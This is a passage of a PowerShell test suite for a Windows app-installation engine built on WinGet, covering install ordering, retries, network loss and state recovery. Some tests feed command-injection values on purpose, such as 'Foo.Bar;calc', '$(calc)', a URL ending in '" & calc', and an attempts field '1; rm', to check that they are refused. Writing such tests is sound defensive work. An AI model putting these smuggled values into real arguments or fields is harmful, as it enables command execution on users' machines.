    $rufus = New-PortableRufus
    $rufus.PortableFiles = @('rufus.exe')
    $store = New-SimPackage '9NP83LWLPZ9K' -Source msstore -Method 'msstore'
    Reset-Sim @((New-SimPackage 'Google.Chrome'), $store, $rufus)
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    Assert-Equal ($script:Sim.Order -join ',') 'Google.Chrome,9NP83LWLPZ9K,Rufus.Rufus' 'order'
    Assert-Equal ($store.Args -join ' ') 'install --id 9NP83LWLPZ9K --exact --source msstore --silent --no-upgrade --accept-package-agreements --accept-source-agreements --disable-interactivity' 'Store command'
    Assert-Equal ($script:Sim.Packages[0].Args -join ' ') 'install --id Google.Chrome --exact --source winget --silent --no-upgrade --accept-package-agreements --accept-source-agreements --disable-interactivity' 'WinGet command unchanged'
}

$tests['manual follow-ups and deselected apps are recorded, never installed, and do not hide real results'] = {
    Reset-Sim @((New-SimPackage 'Google.Chrome'))
    $manual = @(
        @{ key = 'catalog:rustdesk'; displayName = 'RustDesk'; instructions = 'Download the signed installer.'; url = 'https://github.com/rustdesk/rustdesk/releases/latest' },
        @{ key = 'catalog:evil'; displayName = 'Evil'; instructions = 'x'; url = 'https://x.example/" & calc' },
        @{ key = '..\bad'; displayName = 'Bad key'; instructions = 'x'; url = '' }
    )
    $deselected = @(@{ key = 'winget:epicgames.epicgameslauncher'; packageIdentifier = 'EpicGames.EpicGamesLauncher'; source = 'winget'; displayName = 'Epic Games Launcher' })
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ manual = $manual; deselected = $deselected }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'manual items make it a follow-up, not a success'
    $r = Get-Result $c
    $rd = Get-Pkg $r 'rustdesk'
    Assert-Equal $rd.status 'RequiresInteraction' 'manual status'
    Assert-True ($rd.message -match '^Manual action required: Download the signed installer\. \(https://github\.com/rustdesk') 'instructions and URL'
    Assert-True ((Get-Pkg $r 'evil').message -notmatch 'calc') 'unsafe URL dropped'
    Assert-Equal @($r.packages | Where-Object { $_.name -eq 'Bad key' }).Count 0 'invalid key ignored'
    Assert-Equal (Get-Pkg $r 'EpicGames.EpicGamesLauncher').status 'SkippedByUser' 'deselected'
    Assert-Equal $r.counts.skippedByUser 1 'counted'
    Assert-Equal (Get-Pkg $r 'Google.Chrome').status 'Succeeded' 'real package installed'
    Assert-Equal ($script:Sim.Order -join ',') 'Google.Chrome' 'only the real package reached WinGet'
    Assert-True (($r.followUp -join ' ') -match 'RustDesk') 'manual in follow-up'
    Assert-True (($r.followUp -join ' ') -notmatch 'Epic') 'deselected is not a follow-up'
}

$tests['deselected only: Succeeded (a customer choice is not a failure)'] = {
    Reset-Sim @((New-SimPackage 'Valve.Steam'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ deselected = @(@{ key = 'winget:epicgames.epicgameslauncher'; packageIdentifier = 'EpicGames.EpicGamesLauncher'; source = 'winget'; displayName = 'Epic' }) }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
}

$tests['dependencies: a required runtime installs first; an already installed one is not reinstalled'] = {
    Reset-Sim @((New-SimPackage 'Docker.DockerDesktop' -After @('winget:microsoft.wsl')), (New-SimPackage 'Microsoft.WSL'))
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    Assert-Equal ($script:Sim.Order -join ',') 'Microsoft.WSL,Docker.DockerDesktop' 'dependency first even when listed later'
    Reset-Sim @((New-SimPackage 'Microsoft.VCRedist.2015+.x64' 'installed'), (New-SimPackage 'HandBrake.HandBrake' -After @('winget:microsoft.vcredist.2015+.x64')))
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    $r = Get-Result $c
    Assert-Equal (Get-Pkg $r 'Microsoft.VCRedist.2015+.x64').status 'AlreadyInstalled' 'compatible runtime detected by winget list'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 0 'not reinstalled'
    Assert-Equal (Get-Pkg $r 'HandBrake.HandBrake').status 'Succeeded' 'dependent installed'
}

$tests['a 1.0.0-format configuration (no method, manual or deselected keys) still runs unchanged'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $raw = Get-Content -LiteralPath (Join-Path $c.configDirectory 'applications-config.json') -Raw | ConvertFrom-Json
    Assert-True (-not ($raw.PSObject.Properties.Name -contains 'manual')) 'fixture has no 1.1.0 keys'
    Assert-True (-not ($raw.packages[0].PSObject.Properties.Name -contains 'method')) 'no method key'
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
}

$tests['Plan mode lists portable, manual and deselected entries without installing'] = {
    $rufus = New-PortableRufus
    Reset-Sim @($rufus)
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ manual = @(@{ key = 'catalog:filezilla'; displayName = 'FileZilla'; instructions = 'Download it.'; url = '' }); deselected = @(@{ key = 'winget:valve.steam'; packageIdentifier = 'Valve.Steam'; source = 'winget'; displayName = 'Steam' }) }
    $plan = Invoke-WdaPlan $c
    $actions = ($plan.Rows | ForEach-Object { "$($_.Name)=$($_.Action)" }) -join '; '
    Assert-True ($actions -match 'Install \(portable\) \+ shortcut Rufus') "portable ($actions)"
    Assert-True ($actions -match 'FileZilla=Manual action required') 'manual'
    Assert-True ($actions -match 'Steam=SkippedByUser') 'deselected'
    Assert-Equal $rufus.InstallCalls 0 'nothing installed'
}

$tests['Invoke-WdaWinGet refuses unsafe argument tokens'] = {
    $script:WinGet = 'C:\nonexistent\winget.exe'
    foreach ($bad in @('Foo.Bar;calc', 'a b', '"x"', '$(calc)', '--id=x&y', 'x|y')) {
        $threw = $false
        try { [void] (Invoke-WdaWinGet @('install', '--id', $bad)) } catch { $threw = $_.Exception.Message -match 'unsafe' }
        Assert-True $threw "refused '$bad'"
    }
}

$tests['packages only in the native WinGet list are installed too'] = {
    $extra = New-SimPackage 'Extra.Tool'
    Reset-Sim @((New-SimPackage 'Git.Git'), $extra)
    $c = New-AppTestConfig @($script:Sim.Packages[0]) -NativeOnly @($extra)
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    Assert-Equal $extra.InstallCalls 1 'native-only package installed'
}

$tests['Additional Software: manual entries become follow-up; automatic needs hash and signature'] = {
    Reset-Sim @()
    $manual = @{ id = 'm1'; name = 'Manual Tool'; downloadUrl = 'https://example.org/dl'; execution = 'manual'; fileName = ''; sha256 = ''; silentArgs = @(); installerType = 'exe' }
    $badHash = @{ id = 'a1'; name = 'Reviewed A'; execution = 'automatic'; fileName = 'a.exe'; sha256 = ('A' * 64); silentArgs = @('/S'); installerType = 'exe' }
    $good = @{ id = 'a2'; name = 'Reviewed B'; execution = 'automatic'; fileName = 'b.msi'; sha256 = ('B' * 64); silentArgs = @('/qn', 'ALLUSERS=1'); installerType = 'msi' }
    $c = New-AppTestConfig @() -Additional @($manual, $badHash, $good)
    $inst = Join-Path $c.dataRoot 'Applications\installers'
    New-Item -ItemType Directory -Path $inst -Force | Out-Null
    foreach ($f in 'a.exe', 'b.msi') { Set-Content -LiteralPath (Join-Path $inst $f) -Value 'x' }
    $script:Sim.Hashes = @{ 'a.exe' = ('C' * 64); 'b.msi' = ('B' * 64) }
    $o = Invoke-Logons $c
    $r = Get-Result $c
    $byId = @{}; foreach ($a in $r.additionalSoftware) { $byId[$a.id] = $a }
    Assert-Equal $byId['m1'].status 'RequiresInteraction' 'manual'
    Assert-True ($byId['m1'].message -match 'example.org') 'follow-up names the official source'
    Assert-Equal $byId['a1'].status 'Failed' 'hash mismatch'
    Assert-Equal $byId['a2'].status 'Succeeded' 'reviewed installer ran'
    Assert-Equal $script:Sim.Executed.Count 1 'only the verified installer was executed'
    Assert-Equal ($script:Sim.Executed[0][1] -join ' ') '/qn ALLUSERS=1' 'arguments passed as a list'
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'outcome'
}

$tests['Additional Software: a successful reviewed installer alone still finishes Succeeded (as before 1.6.0); its outcome says it was not verified'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $good = @{ id = 'a2'; name = 'Reviewed B'; execution = 'automatic'; fileName = 'b.msi'; sha256 = ('B' * 64); silentArgs = @('/qn'); installerType = 'msi' }
    $c = New-AppTestConfig $script:Sim.Packages -Additional @($good)
    $inst = Join-Path $c.dataRoot 'Applications\installers'
    New-Item -ItemType Directory -Path $inst -Force | Out-Null
    Set-Content -LiteralPath (Join-Path $inst 'b.msi') -Value 'x'
    $script:Sim.Hashes = @{ 'b.msi' = ('B' * 64) }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'every application and the reviewed installer succeeded'
    $r = Get-Result $c
    $a = @($r.additionalSoftware | Where-Object { $_.id -eq 'a2' })[0]
    Assert-Equal "$($a.status) $($a.outcome)" 'Succeeded InstallerSucceededVerificationPending' 'its own outcome stays honest'
    Assert-Equal "$($r.counts.succeeded) $($r.counts.verificationPending)" '2 0' 'counted as a success'
    Assert-True (-not (@($r.followUp) -match 'Reviewed B')) 'no follow-up line for it'
}

$tests['finished run does nothing on later starts'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-WdaMain $c)
    $script:Sim.TaskRemoved = $false
    Assert-Equal (Invoke-WdaMain $c) 'AlreadyFinished' 'second start'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'idempotent'
    Assert-True $script:Sim.TaskRemoved 'task removal retried'
}

$tests['corrupt state file is kept aside and the run continues'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $dir = Join-Path $c.dataRoot 'Applications'
    New-Item -ItemType Directory -Path $dir -Force | Out-Null
    Set-Content -LiteralPath (Join-Path $dir 'state.json') -Value '{ broken'
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'outcome'
    Assert-True (Test-Path -LiteralPath (Join-Path $dir 'state.json.corrupt')) 'corrupt copy kept'
}

$tests['only one application engine instance runs at a time'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $job = Start-MutexHolder $c.mutexName
    try {
        Assert-Equal (Invoke-WdaMain $c) 'AlreadyRunning' 'second instance exits'
        Assert-Equal $script:Sim.Packages[0].InstallCalls 0 'nothing installed'
    } finally {
        $job | Stop-Job -PassThru | Remove-Job -Force
    }
}

$tests['exit code mapping'] = {
    Assert-Equal (ConvertFrom-WdaExitCode 0).Status 'Succeeded' 'S_OK'
    Assert-Equal (ConvertFrom-WdaExitCode -1978335135).Status 'AlreadyInstalled' '0x8A150061'
    Assert-Equal (ConvertFrom-WdaExitCode 0x8A15002B).Status 'AlreadyInstalled' 'UPDATE_NOT_APPLICABLE'
    $r = ConvertFrom-WdaExitCode 0x8A150109
    Assert-Equal "$($r.Status)/$($r.Restart)" 'RequiresRestart/later' 'reboot to finish'
    Assert-Equal (ConvertFrom-WdaExitCode 3010).Status 'RequiresRestart' 'MSI 3010'
    $u = ConvertFrom-WdaExitCode 0x12345678
    Assert-True ($u.Status -eq 'Failed' -and $u.Retry) 'unknown codes are retryable failures'
}

$tests['log records progress and failures'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'), (New-SimPackage 'Bad.Pkg' 'fail'))
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    $log = Get-Content -LiteralPath (Join-Path $c.dataRoot 'Applications\logs\engine.log') -Raw
    foreach ($needle in 'installing App Git.Git (winget:Git.Git) attempt 1/2', '-> Succeeded App Git.Git', '-> Failed App Bad.Pkg [0x8A150008]', 'FINISHED: CompletedWithFailures', 'WinGet: WinGet 1.29.250 works') {
        Assert-True ($log.Contains($needle)) "log contains '$needle'"
    }
}

# ------------------------------------------------------------------------------------------------
# Phase 5: resilience, fault injection and technician recovery
# ------------------------------------------------------------------------------------------------

function Get-StateFile { param([hashtable] $Config) Join-Path $Config.dataRoot 'Applications\state.json' }
function Get-Attempts { param([hashtable] $Config) @(Get-Content -LiteralPath (Join-Path $Config.dataRoot 'Applications\logs\attempts.jsonl') | Where-Object { $_ } | ForEach-Object { $_ | ConvertFrom-Json }) }

$tests['retry policy: bounded exponential backoff with jitter, never above the maximum'] = {
    Reset-Sim
    $c = New-AppTestConfig @() -Overrides @{ maxAttemptsPerPackage = 3 }
    $pol = Get-WdaRetryPolicy $c
    Assert-Equal "$($pol.automatic) $($pol.maxAttempts) $($pol.baseDelaySeconds) $($pol.maxDelaySeconds) $($pol.jitterRatio) $($pol.maxNetworkDeferrals)" 'True 3 60 900 0.2 6' 'defaults for a configuration without a retry block'
    $script:Sim.Random = 0.5
    Assert-Equal ((1..6 | ForEach-Object { Get-WdaBackoffSeconds $pol $_ }) -join ',') '60,120,240,480,900,900' 'doubling, capped'
    $script:Sim.Random = 0.0
    Assert-Equal (Get-WdaBackoffSeconds $pol 1) 48 'jitter -20%'
    $script:Sim.Random = 0.9999
    Assert-Equal (Get-WdaBackoffSeconds $pol 1) 72 'jitter +20%'
    Assert-Equal (Get-WdaBackoffSeconds $pol 5) 900 'jitter never exceeds the maximum delay'
    $wild = New-AppTestConfig @() -Overrides @{ maxAttemptsPerPackage = 99; retry = @{ baseDelaySeconds = 99999; maxDelaySeconds = -5; jitterRatio = 7; maxNetworkDeferrals = 500 } }
    $w = Get-WdaRetryPolicy $wild
    Assert-Equal "$($w.maxAttempts) $($w.baseDelaySeconds) $($w.maxDelaySeconds) $($w.jitterRatio) $($w.maxNetworkDeferrals)" '10 3600 3600 0.5 24' 'out-of-range configuration values are clamped (no unbounded retry)'
    Assert-Equal (Get-WdaRetryPolicy (New-AppTestConfig @() -Overrides @{ retry = @{ automatic = $false } })).maxAttempts 1 'automatic retry off: one attempt per run'
}

$tests['transient failures: waits 60 s then 120 s (backoff) and succeeds on the third attempt'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Flaky' 'fail-twice'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 3 }
    $o = Invoke-Logons $c
    Assert-Equal ($o -join ',') 'Finished:Succeeded' 'one run, no extra restart'
    Assert-Equal ($script:Sim.Waits -join ',') '60,120' 'backoff waits'
    $p = Get-Pkg (Get-Result $c) 'Vendor.Flaky'
    Assert-Equal "$($p.status) $($p.attempts) $($p.lifecycle) $($p.detection)" 'Succeeded 3 Succeeded Installed' 'result'
    Assert-Equal @($p.history).Count 3 'every attempt in the history'
    $a = Get-Attempts $c
    Assert-Equal (($a | ForEach-Object { "$($_.attempt):$($_.result):$($_.class)" }) -join ' ') '1:Failed:Download 2:Failed:Download 3:Succeeded:Success' 'attempts.jsonl (engine 1.6.0: DOWNLOAD_FAILED is class Download)'
    Assert-Equal $a[0].nextAction 'retry after 60 s' 'next scheduled action recorded'
    Assert-Equal $a[0].operationId 'app:winget:vendor.flaky' 'stable operation id'
}

$tests['exhausted retry budget: FailedRetryable, outstanding, exactly maxAttempts installs'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Down' 'fail'), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 3 }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'outcome'
    $r = Get-Result $c
    $p = Get-Pkg $r 'Vendor.Down'
    Assert-Equal "$($p.status) $($p.lifecycle) $($p.failureClass) $($p.retryable) $($p.attempts)" 'Failed FailedRetryable Download True 3' 'classification (engine 1.6.0: Download)'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 3 'no more than the budget'
    Assert-Equal ((@($r.outstanding) | ForEach-Object { $_.operationId }) -join ',') 'app:winget:vendor.down' 'outstanding work recorded'
    Assert-Equal $r.schemaVersion 2 'result schema 2'
    Assert-True ($r.reason -match 'recovery tool') 'reason points to recovery'
    Save-Result $c 'phase5-exhausted'
}

$tests['permanent failures are never retried automatically (integrity, policy, cancelled, not found)'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Hash' 'hash'), (New-SimPackage 'Vendor.Cancel' 'cancel'), (New-SimPackage 'Vendor.Gone' 'notfound'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 3; integrityRetryMinutes = 0 }
    [void] (Invoke-Logons $c)
    $r = Get-Result $c
    Assert-Equal "$((Get-Pkg $r 'Vendor.Hash').lifecycle) $((Get-Pkg $r 'Vendor.Hash').failureClass)" 'FailedPermanent HashMismatch' 'hash mismatch'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'hash mismatch: one attempt only'
    Assert-Equal "$((Get-Pkg $r 'Vendor.Cancel').lifecycle) $((Get-Pkg $r 'Vendor.Cancel').failureClass)" 'ManualActionRequired User' 'user cancellation'
    Assert-Equal $script:Sim.Packages[1].InstallCalls 1 'cancellation: one attempt only'
    Assert-Equal (Get-Pkg $r 'Vendor.Gone').lifecycle 'FailedPermanent' 'not in the source'
    Assert-Equal $script:Sim.Packages[2].InstallCalls 0 'never attempted'
    Assert-Equal @($script:Sim.Waits | Where-Object { $_ -ge 30 }).Count 0 'no backoff wait for permanent failures'
}

$tests['portable download integrity failure: not retried, no shortcut, permanent'] = {
    $pkg = New-SimPackage 'Rufus.Rufus' 'hash' -Method portable -Portable @{ executable = 'rufus*.exe'; shortcut = 'Rufus' }
    Reset-Sim @($pkg)
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 3; integrityRetryMinutes = 0 }
    [void] (Invoke-Logons $c)
    $p = Get-Pkg (Get-Result $c) 'Rufus.Rufus'
    Assert-Equal "$($p.status) $($p.lifecycle) $($p.exitCode)" 'Failed FailedPermanent 0x8A150011' 'integrity'
    Assert-Equal $pkg.InstallCalls 1 'one attempt'
    Assert-Equal $script:Sim.Shortcuts.Count 0 'no shortcut to a file that failed verification'
}

$tests['unknown exit code, installer timeout and package lock contention are retried within the budget'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Odd' 'unknown-once'), (New-SimPackage 'Vendor.Slow' 'timeout-once'), (New-SimPackage 'Vendor.Busy' 'locked-once'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'all three succeed on retry'
    $a = Get-Attempts $c
    Assert-Equal (($a | Where-Object { $_.result -ne 'Succeeded' } | ForEach-Object { "$($_.name)=$($_.class)" }) -join ' ') 'App Vendor.Odd=Unknown App Vendor.Slow=Timeout App Vendor.Busy=Transient' 'classes'
    Assert-Equal ($a | Where-Object { $_.class -eq 'Unknown' }).exitCode '0x80070005' 'unknown code kept'
}

$tests['network lost mid-run: progress kept, nothing failed, resumes when the network is back'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'), (New-SimPackage 'Vendor.Download' 'net-drop'), (New-SimPackage '7zip.7zip'))
    $c = New-AppTestConfig $script:Sim.Packages
    $first = Invoke-WdaMain $c
    Assert-Equal $first 'WaitingForNetwork' 'run stops waiting for the network'
    $st = Read-WdaJson (Get-StateFile $c)
    Assert-Equal $st.packages['winget:git.git'].status 'Succeeded' 'finished work kept'
    $d = $st.packages['winget:vendor.download']
    Assert-Equal "$($d.status) $($d.attempts) $($d.waitingFor) $($d.networkDeferrals)" 'Pending 0 network 1' 'deferred, attempt not held against it'
    Assert-Equal (Get-WdaLifecycle $d) 'WaitingForNetwork' 'lifecycle'
    Assert-Equal $st.packages['winget:7zip.7zip'].status 'Pending' 'others not marked failed'
    Assert-True (-not (Test-Path -LiteralPath (Join-Path $c.dataRoot 'Applications\result.json'))) 'not final'
    $script:Sim.Now = $script:Sim.Now.AddHours(1)
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'resumed and finished'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'Git not reinstalled'
    $p = Get-Pkg (Get-Result $c) 'Vendor.Download'
    Assert-Equal "$($p.attempts) $($p.totalAttempts)" '1 2' 'only the real attempt counts toward the limit'
    Assert-True (@($p.history | Where-Object { $_.countsTowardLimit -eq $false }).Count -eq 1) 'deferral recorded in the history'
}

$tests['Microsoft Store source unavailable: WinGet packages continue, the Store package waits'] = {
    Reset-Sim @((New-SimPackage '9NBLGGH4NNS1' 'store-down' -Source msstore), (New-SimPackage 'Git.Git'), (New-SimPackage '7zip.7zip'))
    $script:Sim.SourceDown = @('msstore')
    $c = New-AppTestConfig $script:Sim.Packages
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForNetwork' 'waits for the source'
    $st = Read-WdaJson (Get-StateFile $c)
    Assert-Equal "$($st.packages['winget:git.git'].status) $($st.packages['winget:7zip.7zip'].status)" 'Succeeded Succeeded' 'other source continued'
    Assert-Equal $st.packages['msstore:9nblggh4nns1'].waitingFor 'source:msstore' 'waiting for that source'
    $script:Sim.SourceDown = @()
    $script:Sim.Now = $script:Sim.Now.AddHours(1)
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'installs when the source is back'
}

$tests['source never returns: deferrals are bounded, then Failed (retryable), no loop'] = {
    Reset-Sim @((New-SimPackage '9NBLGGH4NNS1' 'store-down' -Source msstore), (New-SimPackage 'Git.Git'))
    $script:Sim.SourceDown = @('msstore')
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ retry = @{ maxNetworkDeferrals = 2 } }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'ends'
    Assert-True ($o.Count -le 6) "bounded number of runs ($($o.Count))"
    $p = Get-Pkg (Get-Result $c) '9NBLGGH4NNS1'
    Assert-Equal "$($p.status) $($p.lifecycle) $($p.failureClass)" 'Failed FailedRetryable Source' 'retryable by a technician (engine 1.6.0: SOURCE_OPEN_FAILED is class Source)'
}

$tests['interrupted installer that finished anyway: confirmed, not reinstalled'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Partial' 'fail-but-installed'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'winget list found it before a second attempt'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Vendor.Partial').detection 'Installed' 'detection'
}

$tests['successful exit code without the application: Unconfirmed, follow-up, never a silent success'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Ghost' 'false-success'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'follow-up'
    $r = Get-Result $c
    Assert-Equal (Get-Pkg $r 'Vendor.Ghost').detection 'Unconfirmed' 'detection'
    Assert-True (@($r.followUp | Where-Object { $_ -match 'unconfirmed' }).Count -eq 1) 'listed'
}

$tests['power loss with operations left Running: reconciled with winget list, never stuck'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Done' 'installed'), (New-SimPackage 'Vendor.Notyet'))
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-WdaMain $c)
    # Rewind to a state written just before both installers finished (both left "Installing").
    Reset-Sim @((New-SimPackage 'Vendor.Done' 'installed'), (New-SimPackage 'Vendor.Notyet'))
    $st = Read-WdaJson (Get-StateFile $c)
    foreach ($k in 'winget:vendor.done', 'winget:vendor.notyet') { $st.packages[$k].status = 'Installing'; $st.packages[$k].attempts = 1 }
    $st.final = $null
    Write-WdaJson (Get-StateFile $c) $st
    Remove-Item -LiteralPath (Join-Path $c.dataRoot 'Applications\result.json')
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    $r = Get-Result $c
    Assert-Equal (Get-Pkg $r 'Vendor.Done').status 'Succeeded' 'installed one confirmed'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 0 'and not reinstalled'
    Assert-Equal $script:Sim.Packages[1].InstallCalls 1 'missing one installed once'
    Assert-Equal (Get-Pkg $r 'Vendor.Notyet').attempts 2 'interrupted attempt still counted'
    Assert-True (@((Get-Pkg $r 'Vendor.Done').history | Where-Object { $_.result -eq 'Interrupted' }).Count -eq 1) 'interruption recorded'
}

$tests['state writes are atomic: the last good copy is kept and used when the state is damaged'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'), (New-SimPackage 'Vendor.Later' 'fail'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 1 }
    [void] (Invoke-WdaMain $c)
    $file = Get-StateFile $c
    Assert-True (Test-Path -LiteralPath "$file.bak") 'backup written by every save'
    Assert-True (-not (Test-Path -LiteralPath "$file.tmp")) 'no temporary file left behind'
    # Reopen the finished run, then damage the state as a power loss mid-write would (truncated).
    # Git.Git is "not installed" in the simulation now, so a state rebuilt from scratch would
    # install it again: only the backup can keep the completed operation.
    $st = Read-WdaJson $file; $st.final = $null; Write-WdaJson $file $st -Backup; Write-WdaJson $file $st -Backup
    Remove-Item -LiteralPath (Join-Path $c.dataRoot 'Applications\result.json')
    [IO.File]::WriteAllText($file, '{"version":2,"packages":{"winget:git.git":{"key":"winget:git.')
    $script:Sim.Packages[0].Installed = $false
    $script:Sim.Packages[0].InstallCalls = 0
    $o = Invoke-WdaMain $c
    Assert-Equal $o 'Finished:CompletedWithFailures' 'finishes'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 0 'completed operation not repeated'
    $r = Get-Result $c
    Assert-Equal $r.stateRecoveredFrom 'backup' 'recovered from the backup'
    Assert-Equal (Get-Pkg $r 'Git.Git').status 'Succeeded' 'completed operation preserved'
    Assert-True (Test-Path -LiteralPath "$file.corrupt") 'damaged copy kept for diagnosis'
    Save-Result $c 'phase5-backup'
}

$tests['malformed or untrusted states are rejected, never trusted'] = {
    $bad = @(
        '{"version":99,"packages":{}}',
        '{"version":2,"packages":{"winget:git.git":{"key":"winget:other.pkg","status":"Succeeded","attempts":0}}}',
        '{"version":2,"packages":{"winget:git.git":{"key":"winget:git.git","status":"Hacked","attempts":0}}}',
        '{"version":2,"packages":{"winget:git.git":{"key":"winget:git.git","status":"Pending","attempts":"1; rm"}}}',
        '{"version":2,"packages":[1,2,3]}',
        '{"version":2,"final":"Pwned","packages":{}}'
    )
    foreach ($json in $bad) {
        Reset-Sim @((New-SimPackage 'Git.Git'))
        $c = New-AppTestConfig $script:Sim.Packages
        $dir = Join-Path $c.dataRoot 'Applications'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        [IO.File]::WriteAllText((Join-Path $dir 'state.json'), $json)
        Assert-True ($null -ne (Test-WdaStateShape (ConvertTo-WdaHashtable ($json | ConvertFrom-Json)))) "rejected: $json"
        Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' "fresh, verified run instead: $json"
        Assert-Equal (Get-Pkg (Get-Result $c) 'Git.Git').status 'Succeeded' 'the configuration decides what is installed'
    }
}

$tests['state version 1 (engine 1.0/1.1) is upgraded without reopening completed work'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'), (New-SimPackage 'Vendor.Old' 'fail'), (New-SimPackage '7zip.7zip'))
    $c = New-AppTestConfig $script:Sim.Packages
    $dir = Join-Path $c.dataRoot 'Applications'
    New-Item -ItemType Directory -Path $dir -Force | Out-Null
    $now = $script:Sim.Now.ToString('o')
    $v1 = @{ version = 1; firstStartUtc = $now; installStartUtc = $now; starts = 2; reboots = 0; errors = 0; offlineStarts = 0; everOnline = $true; prepared = $true; restartForPending = $false; bootstrap = $null; final = $null; additional = @{}
             packages = @{ 'winget:git.git' = @{ key = 'winget:git.git'; name = 'App Git.Git'; packageIdentifier = 'Git.Git'; source = 'winget'; status = 'Succeeded'; attempts = 1; exitCode = '0x00000000'; message = 'Installed.'; updatedUtc = $now; restart = ''; restartBoot = ''; interrupted = $false }
                           'winget:vendor.old' = @{ key = 'winget:vendor.old'; name = 'App Vendor.Old'; packageIdentifier = 'Vendor.Old'; source = 'winget'; status = 'Failed'; attempts = 2; exitCode = '0x8A150008'; message = 'Download failed.'; updatedUtc = $now; restart = ''; restartBoot = ''; interrupted = $false } } }
    [IO.File]::WriteAllText((Join-Path $dir 'state.json'), ($v1 | ConvertTo-Json -Depth 6))
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'outcome'
    Assert-Equal "$($script:Sim.Packages[0].InstallCalls) $($script:Sim.Packages[1].InstallCalls)" '0 0' 'Succeeded and Failed stay as they were (no reinstall, no silent retry)'
    Assert-Equal $script:Sim.Packages[2].InstallCalls 1 'unfinished work continues'
    $st = Read-WdaJson (Get-StateFile $c)
    Assert-Equal $st.version 3 'upgraded to the current state version (3 since Phase 6)'
    Assert-Equal @($st.settings.Keys).Count 0 'an empty settings map is added'
    Assert-Equal $st.packages['winget:vendor.old'].operationId 'app:winget:vendor.old' 'new fields added'
    Assert-Equal $st.packages['winget:git.git'].status 'Succeeded' 'status unchanged'
}

$tests['runtime limit (engine 1.8.0): finished work kept; what is left is NotAttempted and retryable, never Failed'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'), (New-SimPackage 'Vendor.Slow' 'fail'), (New-SimPackage '7zip.7zip'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 3; maxRuntimeHours = 1; retry = @{ baseDelaySeconds = 3600; maxDelaySeconds = 3600 } }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'a follow-up for the recovery tool, not a failure'
    $r = Get-Result $c
